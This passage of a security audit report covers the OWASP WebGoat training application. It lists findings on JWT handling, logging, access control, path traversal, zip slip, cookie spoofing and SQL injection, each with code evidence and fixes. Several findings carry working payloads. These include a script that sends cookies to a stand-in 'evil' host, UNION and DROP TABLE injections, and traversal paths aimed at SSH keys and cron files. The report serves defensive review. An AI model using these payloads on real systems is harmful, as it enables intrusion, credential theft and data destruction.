- **Explanation**: The `access_token` cookie (the bearer credential for voting/admin actions) is set without `HttpOnly`, so any XSS in the application can exfiltrate it via `document.cookie`, and without the `Secure` flag, so it is also transmitted over plaintext HTTP where a network attacker can capture it. The same flaw applies to the empty cookie set at lines 125–126. The cookie should be set `HttpOnly`, `Secure`, with a restrictive `Path` and `SameSite`.

### [LOW] JWT tokens never expire
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: The token builder sets only `iat` (incorrectly, 10 days in the future) and never calls `setExpiration`, so no `exp` claim is present and the parser will never throw `ExpiredJwtException`. A stolen or leaked `access_token` remains valid indefinitely, extending the window for replay of the voting/admin capabilities. Tokens should carry a short `exp` claim that the server enforces.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [CRITICAL] SQL Injection in JWT `kid` header allows forging arbitrary tokens
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken directly from the attacker-controlled JWT header and concatenated into a SQL query. An attacker submits a token whose header contains e.g. `{"alg":"HS256","kid":"x' UNION SELECT '<base64-of-chosen-key>' -- "}`. The injected `UNION SELECT` makes the query return a signing key of the attacker's choosing, so the signature check succeeds when the token is signed with that same key. The attacker then sets the `username` claim to `Tom` (or any identity) and the server accepts the forged token as valid. Impact: complete bypass of JWT signature verification, i.e., authentication/authorization bypass and impersonation of arbitrary users (here, unauthorized vote deletion as Tom; in a real application, full account takeover wherever these tokens are trusted). The fix is to use a `PreparedStatement` with a bound parameter for `kid` and to validate/allow-list `kid` values.

### [LOW] Internal exception details returned to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:88`
- **CWE**: CWE-209
- **Evidence**:
```
} catch (SQLException e) {
    errorMessage[0] = e.getMessage();
}
...
if (errorMessage[0] != null) {
    return failed(this).output(errorMessage[0]).build();
}
```
- **Explanation**: Raw `SQLException` messages (and, at line 101, `JwtException.toString()`) are echoed back in the HTTP response. Database error text typically reveals the SQL statement, table/column names, and driver details, which directly assists an attacker in refining the SQL injection in the `kid` header (e.g., turning it into an error-based oracle) and fingerprinting the backend. Log the details server-side and return a generic error message instead.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [MEDIUM] Admin password disclosed in application logs (Base64 is not encryption)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```java
  public LogBleedingTask() {
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
  }
```
- **Explanation**: The credential checked by the `/LogSpoofing/log-bleeding` endpoint is written to the application log at INFO level on every startup, merely Base64-encoded. Base64 is trivially reversible, so anyone who can read the logs — operators, log-aggregation pipelines, anyone with access to container stdout, leaked log archives, or an exposed Spring Boot `logfile` actuator endpoint — can decode the value and authenticate as `Admin` (line 43 compares against this exact value), bypassing the intended authentication check. Secrets must never be logged; if a value must be recorded for this exercise it should be a non-secret token, and real credentials must be hashed, not encoded. (Note: this is the deliberate flaw the WebGoat lesson is built around, but as a code pattern it is a genuine CWE-532 credential-leak weakness.)

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected XSS via blacklist-only sanitization of user input echoed into HTML-rendered output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:32`
- **CWE**: CWE-79
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
  return success(this).output(username).build();
}
return failed(this).output(username).build();
```
- **Explanation**: The raw `username` request parameter is reflected verbatim in the `AttackResult` output (lines 25, 32, 34), which the WebGoat client renders as HTML — the code itself relies on this by converting `\n` to the HTML tag `<br/>` so the forged "log" displays with line breaks. The only defense is a trivial blacklist that rejects the literal strings `<p>` and `<div>`; all other HTML/JavaScript passes through untouched. A payload such as `username=<img src=x onerror=alert(document.cookie)>admin` (or `<script>fetch('//evil/'+document.cookie)</script>admin`) bypasses the check and even satisfies the success condition, since `indexOf("<br/>")` returns `-1`, which is less than the index of `"admin"`, so the payload is echoed back in the success result and executes in the victim's browser. An attacker can craft a link (or a page auto-submitting the POST) that runs arbitrary JavaScript in an authenticated WebGoat user's session, enabling session-cookie theft and actions performed on the victim's behalf. The blacklist approach is inherently bypassable; output should be HTML-encoded at render time (allowing only the intended newline-to-`<br/>` transformation on already-encoded input).

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [HIGH] Password-derived hash exposed through display DTO (sensitive data exposure)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:25`
- **CWE**: CWE-200
- **Evidence**:
```
@Getter
public class DisplayUser {
  // intended to provide a display version of WebGoatUser for admins to view user attributes

  private final String username;
  private final boolean admin;
  private String userHash;
  ...
      this.userHash = genUserHash(user.getUsername(), user.getPassword(), passwordSalt);
```
- **Explanation**: This class is a DTO explicitly built to be rendered to clients ("display version ... for admins to view user attributes"), and Lombok's `@Getter` exposes `getUserHash()`. Whenever the object is serialized (e.g., returned as JSON from a user-listing endpoint), each entry carries a value computed directly from the user's password. Anyone who can read that response — including non-privileged users if the listing endpoint lacks proper authorization checks — obtains a password verifier for every listed account. Since the hash is generated with a static, predictable salt (see next finding), the attacker can crack it offline and recover plaintext passwords, leading to mass credential disclosure and account takeover. A password-derived value should never be included in a display/response object at all.

### [MEDIUM] Password hashing uses fast SHA-256 with a static, predictable salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:35`
- **CWE**: CWE-760
- **Evidence**:
```
    MessageDigest md = MessageDigest.getInstance("SHA-256");
    // salting is good, but static & too predictable ... short too for a salt
    String salted = password + passwordSalt + username;
    byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
    return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: SHA-256 is a fast general-purpose digest, not a password-hashing scheme — it provides no work factor or memory hardness, so offline guessing runs at billions of candidates per second on commodity GPUs. The salt is static (identical for all users), short, and predictable — the code comment itself acknowledges this — and the username is appended at a known position. An attacker who obtains any `userHash` (exposed via this DTO) can run an unconstrained offline dictionary/brute-force attack, and because the salt never varies, precomputed tables can be reused across all users. A memory-hard KDF with a per-user random salt (Argon2id, bcrypt, PBKDF2) should be used instead.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hard-coded, predictable password salts (crypto misuse)
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14`
- **CWE**: CWE-759
- **Evidence**:
```
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The lesson's user-password hashing uses fixed, hard-coded salt constants that are compiled into the application and shared by all users. Because the salts are static and fully predictable, they provide no protection against precomputation: any attacker who obtains the password hashes derived with these salts (e.g., by abusing the missing-function-level access-control flaw this lesson exposes, or any other read access to the user store) can prebuild dictionary/rainbow tables for these exact salt values and crack every hash simultaneously, rather than per-user. Salts must be generated at runtime with a cryptographically random source (`SecureRandom`) and be unique per hash, never embedded as source-code constants.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user creation allows privilege escalation via mass assignment
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:81`
- **CWE**: CWE-862
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
```
- **Explanation**: The user-creation endpoint performs no authorization check at all — unlike the GET handler `usersFixed` (lines 65–74), which at least verifies `currentUser.isAdmin()`, the POST handler accepts requests on both `/access-control/users` and the "fixed" `/access-control/users-admin-fix` endpoint from any authenticated user. Additionally, the entire `User` entity is bound directly from the request body (`@RequestBody User newUser`), so the client controls every field, including the `admin` role flag (mass assignment, CWE-915). An attacker with a low-privileged account can simply POST `{"username":"hacker","password":"pass","admin":true}` and immediately obtain an administrator account, achieving full privilege escalation. The commented-out TODO at line 92 ("implement delete method with id param and authorization") confirms authorization was never implemented for these endpoints.

### [HIGH] Unauthorized disclosure of all user accounts including password hashes
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:54`
- **CWE**: CWE-862
- **Evidence**:
```java
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: Both GET variants of `/access-control/users` (the JSON service at line 54 and the HTML view at line 33) enumerate every user in the repository with no authorization check — no role check, no ownership check. Each returned `DisplayUser` is constructed from the full `User` entity together with the password salt, i.e., it contains a hash derived from the user's real password (including hashes of admin users, built with `PASSWORD_SALT_SIMPLE` at line 43). Any authenticated user can retrieve all usernames, roles, and password hashes and then crack them offline to take over other accounts, including administrator accounts. This directly feeds the privilege escalation above.

### [MEDIUM] Hardcoded, predictable salt used for password hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:7`
- **CWE**: CWE-759
- **Evidence**:
```java
import static org.owasp.webgoat.lessons.missingac.MissingFunctionAC.PASSWORD_SALT_ADMIN;
import static org.owasp.webgoat.lessons.missingac.MissingFunctionAC.PASSWORD_SALT_SIMPLE;
...
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: The salt used to derive the displayed password hashes is a hardcoded compile-time constant (`PASSWORD_SALT_SIMPLE` / `PASSWORD_SALT_ADMIN`), identical for every user and shipped in the source code. Since the resulting hashes are exposed through the unauthenticated listing endpoints above, an attacker can precompute dictionaries or rainbow tables for these two known static salts and recover weak passwords in seconds. A unique, randomly generated per-user salt stored alongside the hash would be required to prevent this.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via unvalidated user-supplied URL parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into the Spring `redirect:` view prefix without any validation against an allowlist of trusted destinations. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://attacker.example.com/phish` and distribute it to victims; the server responds with a 302 redirect to the attacker-controlled site, making phishing pages appear to originate from the trusted application domain. If the endpoint is ever reached with sensitive query parameters (e.g., tokens or session identifiers in the referer or URL), those would be forwarded to the attacker's server. The open redirect can also be abused as a redirector to bypass URL filters/SSRF defenses that trust the application's domain.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal in profile upload via unsanitized `fullName` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:41`
- **CWE**: CWE-22
- **Evidence**:
```java
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The `fullName` request parameter is fully attacker-controlled and is passed to the upload routine (`ProfileUploadBase.execute`) without any validation, canonicalization, or stripping of path separators. In the base class it is used to construct the destination path (`new File(uploadDirectory, fullName)`), so a crafted value such as `../../../../../etc/passwd` (or `..\..\evil.jsp` on Windows) causes the uploaded file content to be written outside the intended per-user directory `<webgoatHome>/PathTraversal/<username>`. This yields an arbitrary file write with attacker-controlled content as the application's OS user: overwriting configuration files, dropping files into served or executed locations, or corrupting system files — which can escalate to remote code execution. (This is the deliberately vulnerable endpoint of the WebGoat "Path Traversal" lesson, but the traversal weakness is real and exploitable against a running instance.)

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal in profile upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
try {
  var uploadedFile = new File(uploadDirectory, fullName);
  uploadedFile.createNewFile();
  FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is an attacker-controlled request parameter that is concatenated into a `File` path with no canonicalization, validation, or allow-listing. A request with `fullName=../../../../tmp/evil.jsp` (or `~/.ssh/authorized_keys`, cron entries, application config files, etc.) resolves outside `webGoatHomeDirectory/PathTraversal/<user>`, letting an authenticated user create or overwrite any file writable by the application process with fully attacker-controlled content — arbitrary file write that commonly escalates to remote code execution. The `attemptWasMade()` canonical-path check at line 55 runs *after* the file has already been written, so it only detects the traversal for scoring purposes and provides no prevention. `File.createNewFile()`/`FileCopyUtils.copy()` will also silently overwrite existing files at the traversed target, enabling destructive attacks against server files.

### [LOW] Unsanitized username concatenated into filesystem paths used for recursive deletion
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: `username` is concatenated into a path without sanitization (same pattern at line 103 in `getProfilePictureAsBase64`). If a username containing `../` can be registered (no validation is performed in this code and `execute()` also accepts `username` as a parameter), the resulting path escapes the intended directory, and `FileSystemUtils.deleteRecursively()` would delete an arbitrary directory tree outside `webGoatHomeDirectory` while `Files.createDirectories()` creates directories at attacker-chosen locations. Rated LOW only because `username` normally comes from the authenticated session (`@CurrentUsername`); exploitability depends on the registration flow not restricting the character set.

### [LOW] Internal exception message disclosed in upload error response
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:64`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (IOException e) {
  return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw `IOException` message is returned to the client in the attack result output. Messages from `File.createNewFile()`/`FileCopyUtils.copy()` (e.g., `FileNotFoundException`) embed the fully resolved server filesystem path of the attempted write, leaking directory structure, installation paths, and confirming which traversal targets exist or are permission-denied. This information disclosure helps an attacker refine the path-traversal write above and map the server filesystem.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Incomplete path traversal sanitization via naive `../` stripping (bypassable blacklist)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal for the uploaded file name is a single-pass removal of the literal string `"../"`. This blacklist-style sanitization is trivially bypassable:
  - `....//` collapses back into `../` after the replacement (removing the inner `../` leaves `../`), so an input like `....//....//....//tmp/evil.txt` traverses outside the intended directory.
  - On Windows deployments, `..\` backslash separators are not handled at all, so `fullNameFix=..\..\evil.txt` traverses directly.
  - Absolute paths (e.g., `/etc/passwd` or `C:\webgoat\...`) and URL-encoded forms are unaffected by the filter.

An attacker can supply a crafted `fullNameFix` parameter to the `POST /PathTraversal/profile-upload-fix` endpoint and have the uploaded file written to an arbitrary location outside the intended profile directory (arbitrary file write/overwrite). Depending on where the file lands (e.g., web-served directories, startup scripts, cron directories, configuration files), this can escalate to remote code execution or full system compromise. The correct fix is to normalize and validate the resolved canonical path against the allowed base directory (e.g., `Path.normalize()` + `startsWith(baseDir)` check) rather than stripping traversal sequences from untrusted input.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal via URL-decoding bypass of the query-string blacklist
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94-101`
- **CWE**: CWE-22
- **Evidence**:
```
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The filter inspects the *raw* query string returned by `getQueryString()`, while the sink uses `request.getParameter("id")`, which URL-decodes its input. A request such as `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret` contains no literal `..` or `/` in the query string, so the check passes, but after decoding `id` becomes `../../path-traversal-secret`, resolving to `webGoatHomeDirectory/path-traversal-secret.jpg` — outside `catPicturesDirectory`. Because `File.getName()` then contains `path-traversal-secret.jpg`, the file contents are returned to the attacker verbatim. The same bypass lets an attacker read any existing file whose path ends in `.jpg` outside the intended directory (and on Windows, `..\` traversal works even unencoded since backslash is not blacklisted). This is a canonicalization failure: validation performed on the encoded form of input that is later decoded before use in a file path.

### [MEDIUM] Arbitrary directory listing disclosure through attacker-controlled path
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114-118`
- **CWE**: CWE-548
- **Evidence**:
```
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the endpoint responds with a comma-delimited listing of all files in the parent directory of the attacker-controlled path (`catPicture.getParentFile().listFiles()`). Combined with the URL-encoding bypass of the `..`/`/` filter, a request like `GET /PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fdoes-not-exist` makes the server enumerate and return the contents of any directory reachable by the traversal (application home, user homes, configuration directories), disclosing file names and internal filesystem structure that aids further attacks.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip – arbitrary file write via unvalidated ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
        Enumeration<? extends ZipEntry> entries = zip.entries();
        while (entries.hasMoreElements()) {
          ZipEntry e = entries.nextElement();
          File f = new File(tmpZipDirectory.toFile(), e.getName());
          InputStream is = zip.getInputStream(e);
          Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
        }
```
- **Explanation**: The ZIP entry name (`e.getName()`) is fully attacker-controlled and is concatenated into the target path without any canonicalization or containment check. `new File(parentDir, name)` does not normalize `..` segments, so an uploaded archive containing entries such as `../../../../etc/cron.d/pwn`, `../../../../.ssh/authorized_keys`, or `../../../webapps/.../shell.jsp` causes `Files.copy` to write the attacker-supplied entry content to arbitrary locations outside the temporary directory, wherever the server process has write permissions. An authenticated user can upload such a crafted ZIP to `POST /PathTraversal/zip-slip` and achieve arbitrary file write, which typically escalates to remote code execution (overwriting cron jobs, startup scripts, or application files). The extraction loop must validate that the normalized entry path remains within the target directory (and reject absolute paths) before copying.

### [MEDIUM] Path traversal via attacker-controlled multipart filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```
      var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
      FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is taken verbatim from the client's multipart request (a raw HTTP client can send any value, including path separators). `Path.resolve()` with a relative name like `../../evil.zip` or an absolute path like `/tmp/evil.zip` resolves outside the temporary directory, and `FileCopyUtils.copy` then writes the fully attacker-controlled upload bytes to that location. The only restriction is the `.endsWith(".zip")` check at line 58, so an attacker can overwrite any `.zip`-suffixed file on the host (e.g., archives consumed by other processes or scheduled jobs), corrupting data or seeding malicious content. The filename should be stripped to its base name (or replaced with a random name) before use.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via forgeable authentication cookie (no server-side session or integrity check)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87`
- **CWE**: CWE-287
- **Evidence**:
```
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
```
- **Explanation**: The endpoint treats a client-supplied cookie (`spoof_auth`) as a self-contained authentication credential: the user's identity is recovered by decoding the cookie value (`EncDec.decode`) and accepted without any server-side session validation, MAC/HMAC, or per-session secret. The cookie is produced by a deterministic, reversible encoding of the username only (`EncDec.encode(lowerCasedUsername)`, line 73), and the encoded value is even echoed back to the user on successful login (line 80). An attacker who logs in with their own credentials (e.g., `webgoat`/`webgoat`), or who reverse-engineers the static `EncDec` scheme shipped in the same codebase, can compute a valid cookie value for the victim account `tom` (or `admin`) and replay it to `/SpoofCookie/login`, being fully authenticated as that user without knowing their password. This is an authentication bypass / user impersonation (the lesson is explicitly built around this flaw).

### [LOW] Hardcoded plaintext credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798
- **Evidence**:
```
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Account credentials, including for the privileged-sounding `admin` account and the `tom` account, are hardcoded in plaintext in the source. Anyone with access to the source or the compiled artifact (JAR) obtains valid login credentials for every account handled by this endpoint, defeating password-based authentication entirely.

### [LOW] Authentication cookie set without HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004
- **Evidence**:
```
      Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
      newCookie.setPath("/WebGoat");
      newCookie.setSecure(true);
      response.addCookie(newCookie);
```
- **Explanation**: The `spoof_auth` cookie is an authentication credential (replaying it authenticates the holder), but `setHttpOnly(true)` is not called. The cookie is therefore readable from JavaScript via `document.cookie`, so any (stored or reflected) XSS in the application allows an attacker to exfiltrate the cookie value and impersonate the victim by replaying it.

### [LOW] Internal exception messages disclosed in attack output
- **File**: `src/main/java/org/owasp.webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209
- **Evidence**:
```
      return failed(this).output(e.getMessage()).build();
```
- **Explanation**: Raw exception messages thrown by the decoding routine (`EncDec.decode`) are returned verbatim to the client. This leaks internal implementation details (e.g., crypto/padding error specifics) to unauthenticated users, aiding offline analysis of the cookie-encoding scheme and forging of valid authentication cookies.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Cookie values protected only by reversible obfuscation — no integrity or authenticity (cookie spoofing)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-345
- **Evidence**:
```
    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
```
- **Explanation**: The "encoding" is a purely reversible chain — `Base64(hex(reverse(value + SALT)))` — with no keyed hash, MAC, or signature. `decode()` simply reverses the chain and truncates the last 10 characters; it performs no verification at all, so any crafted input "decodes" successfully. An attacker who receives one legitimate encoded cookie can decode it, recover the static `SALT` (it is embedded verbatim as the trailing 10 characters of every decoded value, and is trivially isolated by encoding a known value), and then forge arbitrary cookie values — e.g., another user's identity or a privileged role — re-encode them with the recovered salt, and have the server accept them as authentic. This enables cookie spoofing/privilege escalation. The value must be protected with a server-side secret (e.g., HMAC-SHA256) or a signed/encrypted session mechanism, not reversible encoding.

### [LOW] Static "secret" salt generated from a non-cryptographic PRNG with a small keyspace
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:16`
- **CWE**: CWE-330
- **Evidence**:
```
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);
```
- **Explanation**: The salt acting as the only secret is produced by Apache Commons `RandomStringUtils`, which is backed by `java.util.Random` — a predictable, time-seeded, non-cryptographic PRNG — and limited to 10 alphabetic characters (26^10 ≈ 2^47 keyspace), making offline brute force feasible. It is also generated once and fixed for the entire JVM lifetime and shared across all users, so a single recovered salt forges cookies for every user of the deployment. A secret used for authenticity must come from `SecureRandom`, be of adequate length, and be stored server-side — though any such salt is moot here as long as the scheme itself remains reversible (see the finding above).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via concatenated request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```
public AttackResult completed(@RequestParam(value = "userid_6a") String userId) {
    return injectableQuery(userId);
}

...
    query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
    ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The raw HTTP request parameter `userid_6a` flows unchecked into `injectableQuery()`, where it is concatenated directly into the SQL string (line 54) and executed with a plain `Statement.executeQuery()` (line 72) instead of a `PreparedStatement`. An attacker can close the quote and append arbitrary SQL, e.g. `Smith' UNION SELECT userid, user_name, password, cookie, cookie, cookie, userid FROM user_system_data --`, to read any table in the database, including the `user_system_data` table that stores user passwords. The code even documents a working exploit payload in the comment at lines 46–47. Impact: any client able to reach `POST /SqlInjectionAdvanced/attack6a` obtains full read access to the backend database and can exfiltrate credentials. Although this is an intentionally vulnerable WebGoat training lesson, the injection point itself is real and remotely exploitable exactly as written.

### [LOW] Verbose error messages and SQL query reflected to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:59`
- **CWE**: CWE-209
- **Evidence**:
```
      return failed(this)
          .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
          .build();
```
- **Explanation**: On any exception, the full internal class name, the raw database driver exception message (line 59; same pattern with `sqle.getMessage()` at line 90), and the completely assembled SQL statement are returned verbatim in the HTTP response. Database error text leaks schema, table, and type information, and echoing the constructed query confirms injection syntax to the attacker, making error-based/UNION-based SQL injection against the endpoint above substantially easier and aiding backend fingerprinting. Error details should be logged server-side and replaced with a generic message in the response.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection via direct concatenation of `action_string` into query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The attacker-controlled `action_string` request parameter (bound at line 43 to `POST /SqlInjection/attack10`) is concatenated directly into the SQL statement, which is executed with a plain `java.sql.Statement` — no `PreparedStatement`, parameter binding, escaping, or validation. An attacker can terminate the LIKE literal and inject arbitrary SQL: `%' OR '1'='1--` to dump all rows, `%' UNION SELECT <cols> FROM <any_table>--` to exfiltrate data from other tables, or `'; DROP TABLE access_log--` to destroy data (this is exactly the lesson's intended solution). The query runs with the privileges of the application datasource user, so exploitation yields read/modify/delete access to the backend database.

### [MEDIUM] Reflected XSS through unsanitized exception message in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:80`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: The raw `SQLException.getMessage()` text is concatenated into the HTML `output` field of the `AttackResult` returned to the client, where the WebGoat UI renders it as HTML. Database error messages frequently echo back fragments of the offending query or converted data values, which the attacker controls via `action_string` (e.g., by forcing a conversion error whose message contains `<img src=x onerror=alert(document.cookie)>`). The payload is reflected verbatim into the victim's browser and executes in the context of the authenticated user's session. The same unescaped pattern exists in the outer catch block at line 91.

### [LOW] Information exposure through raw database error messages returned to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:91`
- **CWE**: CWE-209
- **Evidence**:
```java
return failed(this)
    .output("<span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
